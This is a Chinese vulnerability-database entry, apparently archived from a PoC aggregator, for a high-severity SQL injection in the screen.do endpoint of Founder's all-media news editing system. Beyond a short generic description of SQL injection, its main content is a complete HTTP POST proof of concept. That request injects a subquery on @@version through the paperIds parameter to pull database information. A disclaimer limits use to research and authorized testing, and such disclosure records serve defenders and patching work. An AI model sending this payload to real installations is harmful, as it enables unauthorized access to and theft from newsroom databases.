---
title: 方正畅享全媒体采编系统 screen.do SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 方正
product: 方正畅享全媒体采编系统
published: '2024-11-01'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/98867a2b-255c-4cb1-99a2-691c078eff44
biupoc_url: https://poc.biu.life/ti/wsIPRadOqIbHC0QZK4hrqW_BW47sJQATaNyxKC3_NoiwhltUPco0l75qJiGc4ugayUEUb-8CtAJy7WhcDB9RBL78oqNi9ipnI8DQbEn9_Ij0j3ADUss
references: []
---

# 方正畅享全媒体采编系统 screen.do SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wsIPRadOqIbHC0QZK4hrqW_BW47sJQATaNyxKC3_NoiwhltUPco0l75qJiGc4ugayUEUb-8CtAJy7WhcDB9RBL78oqNi9ipnI8DQbEn9_Ij0j3ADUss) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：方正畅享全媒体采编系统
- **收录日期**：2024-11-01
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /newsedit/newsplan/screen.do HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Content-Type: application/x-www-form-urlencoded
Connection: close
 
method=getPaperLayoutList&pageNo=1&pageSize=5&paperDate=2022-11-30&paperIds=123+AND+2675+in+(select+@@version)&terminalType=123
```

独立文件：[`pocs/2024/2024_方正畅享全媒体采编系统-screen-do-sql注入漏洞.http`](../../pocs/2024/2024_方正畅享全媒体采编系统-screen-do-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/98867a2b-255c-4cb1-99a2-691c078eff44
- 无
